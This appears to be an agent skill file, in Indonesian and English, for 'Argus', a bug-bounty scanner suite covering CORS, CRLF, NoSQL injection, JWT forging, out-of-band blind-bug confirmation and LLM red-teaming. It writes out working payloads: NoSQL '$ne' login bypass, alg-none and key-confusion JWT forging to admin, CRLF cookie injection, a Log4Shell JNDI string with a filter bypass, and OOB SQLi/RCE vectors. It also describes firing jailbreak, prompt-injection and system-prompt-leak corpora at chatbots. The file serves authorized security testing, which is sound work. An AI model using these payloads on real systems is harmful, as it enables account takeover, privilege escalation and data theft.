---
name: argus
description: "Use when scanning CORS, CRLF, NoSQL, JWT or LLM flaws."
version: 2.0.0
author: Hermes Agent
license: MIT
tags: [cors, crlf, nosqli, jwt, oob, scanner]
triggers:
  - "API memantulkan Origin atau punya header ACAO/ACAC mencurigakan"
  - "parameter masuk redirect, Location, log, atau response header"
  - "login JSON/Mongo dan curiga operator injection"
  - "butuh konfirmasi blind SSRF/XXE/SQLi/RCE lewat OOB"
  - "fitur chatbot/agent/LLM perlu diuji dengan korpus canary"
dependencies: [python3, interactsh-client]
metadata:
  hermes:
    category: claude-code-imports
    tags: [cors, crlf, nosql, jwt, oob]
    related_skills: [web2-vuln-classes, llm-redteam, bug-bounty, hx-ssrf-poc]
---

# ARGUS — THE ALL-SEEING SCANNER SUITE

## When to use

Argus — the all-seeing scanner suite. Six automated "eyes" that surface what ordinary scans miss:
dua kelas web2 paling umum (CORS, CRLF), permukaan NoSQL, pemalsuan JWT, **konfirmasi blind bug via OOB**
(mata yang melihat yang tak terlihat — membuka seluruh pita severitas), dan red-team LLM otomatis.
Semua Python murni, tanpa dependensi baru; logika inti bisa diuji offline.

> Named for Argus Panoptes, the hundred-eyed giant. Six "eyes" that surface what
> ordinary scans miss: two of the most common web2 classes (CORS, CRLF), the
> NoSQL "db" surface, JWT forging, **blind-bug confirmation via OOB** (the eye
> that sees the invisible — unblocks an entire severity band), and automated LLM
> red-teaming. All pure-Python, no new deps. Core logic is offline-testable.

**Bukan untuk:** bug in-band berbasis payload (XSS/SQLi/upload → `web2-vuln-classes`); audit agent ter-deploy (→ `agentic-app-audit`); memilih target/scope (→ `bb-methodology`); eksekusi exploit menjadi RCE penuh.

---

## Langkah kerja

1. Petakan endpoint yang mencerminkan input ke header/redirect/query (CORS, CRLF) dan titik login JSON.
2. Jalankan modul yang cocok menurut tabel routing; beri `--cookie`/`--header` sesi hidup bila perlu.
3. Untuk bug blind: pasang listener `/oob`, suntikkan template bermarker per titik, lalu korelasikan callback.
4. Untuk JWT: `--analyze` dulu, lalu `--alg-none`/`--confuse`/`--crack`; replay token ke endpoint ber-autentikasi.
5. Konfirmasi setiap kandidat dengan baseline pembanding (status, panjang body, waktu) sebelum lapor.
6. Susun rantai dampak (lihat CHAINS) dan bukti minimal yang bisa diulang.

## 0. ROUTING — which tool for what

| Signal on the target | Tool / command |
|---|---|
| API reflects `Origin`, or `ACAO`/`ACAC` headers seen | `/cors` |
| Param reaches a redirect / `Location` / log / response header | `/crlf` |
| JSON login or `{user,pass}` body, Mongo/Mongoose stack | `/nosqli` |
| `Authorization: Bearer …` / JWT in cookie or storage | `/jwt-scan` |
| Suspected **blind** SSRF/XXE/SQLi/RCE (no in-band signal) | `/oob` |
| Chatbot / agent / LLM feature | `/llm-redteam` |

---

## 1. CORS — `/cors`

```bash
bughunter/tools/cors_scanner.py https://api.target.com/me --cookie "session=..."
bughunter/tools/cors_scanner.py -l recon/target.com/urls/api.txt --json
```

Sends crafted `Origin` headers, classifies `Access-Control-Allow-Origin` /
`Access-Control-Allow-Credentials`:

- **CRITICAL** — reflects attacker origin **with** `ACAC: true` → cookie-auth'd cross-origin read (account-data exfil).
- **HIGH** — `null` origin trusted with credentials.
- **MEDIUM** — reflects without creds (exploitable when auth = non-cookie token), or trusts http downgrade.
- Probes suffix/prefix regex bypass (`target.com.evil`, `notarget.com`) and subdomain trust (chains with takeover).

**Always pass `--cookie` with a live session** — the credentialed path is the win.

## 2. CRLF / host-header — `/crlf`

```bash
bughunter/tools/crlf_scanner.py "https://target.com/r?u=x" --host-header
```

Injects encoded CRLF (`%0d%0a`, double-encoded, UTF-8 overlong `%E5%98%8A%E5%98%8D`)
trying to land `Set-Cookie: …` in the response. `--host-header` also tests
`Host` / `X-Forwarded-Host` / `Forwarded` injection and flags attacker-host
reflection in `Location` (password-reset poisoning). Impact: session fixation,
open redirect, cache poisoning, reset poisoning.

> `urllib` strips raw `\r\n` from URLs by design — the **encoded** variants are
> what actually go on the wire.

## 3. NoSQL injection — `/nosqli`

```bash
bughunter/tools/nosqli_scanner.py --login https://t/api/login --user-field email --pass-field password
bughunter/tools/nosqli_scanner.py --query "https://t/api/items?id=1"   # emits bracket variants
```

- Operator auth-bypass: `{"email":{"$ne":null},"password":{"$ne":null}}`
- Bracket syntax (Express/qs): `email[$ne]=&password[$ne]=`
- `$where` time-based blind: `{"$where":"sleep(5000)"}` → server-side JS eval = **CRITICAL**

Sends a wrong-credential baseline first, flags a finding when status flips
401→200, body length jumps >25%, or the `$where` payload delays the response ≥3.5 s.
Dua varian yang perlu dibedakan (PortSwigger): **syntax injection** (memutus sintaks query) dan
**operator injection** (menyisipkan operator seperti `$ne`/`$where`).

## 4. JWT attacks — `/jwt-scan` (offline)

```bash
bughunter/tools/jwt_scanner.py "$TOKEN" --analyze
bughunter/tools/jwt_scanner.py "$TOKEN" --alg-none --set role=admin
bughunter/tools/jwt_scanner.py "$TOKEN" --confuse --public-key jwks_pub.pem --set role=admin
bughunter/tools/jwt_scanner.py "$TOKEN" --crack --wordlist secrets.txt
```

- `--alg-none` — strip signature, set `alg` to none/None/NONE/nOnE.
- `--confuse` — RS256→HS256: re-sign with the server's **public** key as HMAC secret.
- `--crack` — brute the HS256 secret.
- `--analyze` — flags `alg=none`, missing `exp`, trust-bearing claims (`role`/`is_admin`/`scope`), `kid` (probe for traversal/SQLi).

Get the public key from `/.well-known/jwks.json` or `/jwks.json`. Replay the
forged token against an authed endpoint — acceptance = **auth bypass / privesc**.

## 5. Out-of-band confirmation — `/oob`  ⭐

The highest-leverage tool. Confirms **blind** bugs that have no in-band signal by
correlating interactsh callbacks to the firing payload.

```bash
# 1. listener (prints your OOB domain, streams interactions)
bughunter/tools/oob_listener.py --listen > inter.jsonl
# 2. payloads embedding a unique marker per injection point
bughunter/tools/oob_listener.py --payloads cXXXX.oast.fun --json > payloads.json
# 3. correlate received callbacks
bughunter/tools/oob_listener.py --correlate inter.jsonl --payloads-file payloads.json
```

Covers blind SSRF, XXE (incl. OOB-DTD exfil), SQLi (MSSQL `xp_dirtree` / MySQL
`LOAD_FILE` / Oracle `UTL_HTTP` / Postgres `COPY…PROGRAM`), RCE
(`curl`/`nslookup`/backticks), and Log4Shell (`${jndi:ldap://…}` + `${lower:j}`
filter bypass). Needs `interactsh-client` for the listener; payload generation + correlation
work offline without it.

**Why it matters:** without OOB you cannot *prove* blind SSRF/XXE/SQLi/RCE — a
whole band of Critical findings is otherwise un-submittable.

## 6. LLM red-team — `/llm-redteam`

```bash
bughunter/tools/llm_redteam.py --url https://t/api/chat --field message
bughunter/tools/llm_redteam.py --url https://t/api/chat \
  --template '{"messages":[{"role":"user","content":"{{PAYLOAD}}"}]}' \
  --response-path choices.0.message.content --category jailbreak
```

Fires a categorized corpus — `prompt-injection`, `jailbreak`,
`system-prompt-leak`, `data-exfil`, `indirect-injection`, `guardrail-bypass` —
and uses a **canary token** (`RT_PWNED_xxxx`) for reliable hit detection.
`--header "Authorization: Bearer …"` for authed bots.

> A bare injection is **Informational** until chained. Escalate to chatbot IDOR,
> data exfil (the markdown-beacon hit proves a channel), or RCE if the agent has
> a code/tool capability. See `web2-vuln-classes` §11 and `bug-bounty` (Agentic AI, ASI01–ASI10).

---

## CHAINS

- CORS credentialed read → harvest CSRF token / PII / API key → ATO.
- Subdomain-trust CORS + subdomain takeover = clean credentialed-read exploit.
- JWT forge (`--alg-none`/`--confuse` + `--set role=admin`) → privesc → IDOR sweep.
- Blind SSRF (confirmed via `/oob`) → cloud metadata → credential theft.
- LLM indirect injection → chatbot IDOR / exfil channel.

## Edge case

- **ACAO `*` dengan kredensial**: browser menolak kombinasi `*` + credentials; cek `ACAC: true` dan origin yang dipantulkan, bukan hanya wildcard.
- **Refleksi tanpa split**: nilai `%0d%0a` yang tampil sebagai teks di header belum tentu split; cek header/body kedua atau decoding ganda di downstream.
- **Serialiser menolak CR/LF**: Node/Python modern menolak control char; celah bisa hilang atau hanya muncul lewat overlong/encoding alternatif.
- **`$where` tidak tersedia**: MongoDB modern membatasi eval server-side; fallback ke operator injection dan perbandingan boolean.
- **JWT `kid` traversal**: butuh endpoint yang membaca key dari path; uji terpisah dari `alg=none`.
- **Rate limit**: scanner mengirim banyak request; beri jeda, kecilkan daftar, catat 429.
- **OOB tidak bisa keluar**: jaringan target memblokir DNS/HTTP keluar; pertimbangkan listener di port lain atau catat sebagai tidak terbukti.

## Guardrail

- Hanya target dengan izin/scope yang diuji; jangan menembak host pihak ketiga di luar scope.
- Jangan menjadikan scanner bukti akhir: konfirmasi manual dengan baseline dan respons nyata.
- Untuk `$where`/time-based: batasi delay (≤5 dtk) agar tidak menjadi DoS.
- Jangan mengeksploitasi data yang ditemukan; ambil bukti minimal (canary/record milik sendiri).
- Simpan cookie/token sesi di berkas 0600 dan redaksi di laporan.

## Kriteria selesai

- [ ] Modul yang relevan dijalankan dan keluarannya tersimpan.
- [ ] Setiap kandidat temuan punya pembanding baseline dan bukti (status/body/waktu atau callback OOB).
- [ ] Temuan JWT/CORS diuji replay pada endpoint ber-autentikasi.
- [ ] Rantai dampak ditulis; temuan tanpa dampak ditandai Informational.
- [ ] Tidak ada target di luar scope yang dipindai.

## Verifikasi

- Jalankan ulang perintah kunci 2×; hasil harus sama (stabil), bukan sekali jalan.
- Uji satu kasus sah dan satu kasus salah; keduanya harus memberi status berbeda.
- Klaim selesai hanya setelah keluaran alat diperiksa, bukan setelah berkas ditulis.

## Sumber

- `https://portswigger.net/web-security/nosql-injection` — syntax vs operator injection, fuzz string MongoDB, konfirmasi boolean (dibuka 2026-12-21).
- `https://dedsecops.com/blog/dast-crlf-header-injection-confirmation` — membedakan refleksi header dari split nyata, CWE-113, batas serialiser (dibuka 2026-12-21).
- `https://github.com/cross-origin-cors-reference/cors-misconfig-scanner` — kelas kesalahan validasi Origin (prefix/suffix/regex/echo), nilai `ACAC` (dibuka 2026-12-21).
- `https://genai.owasp.org/llmrisk/llm01-prompt-injection/` — prompt injection langsung/tidak langsung sebagai dasar modul LLM (dibuka 2026-12-21).
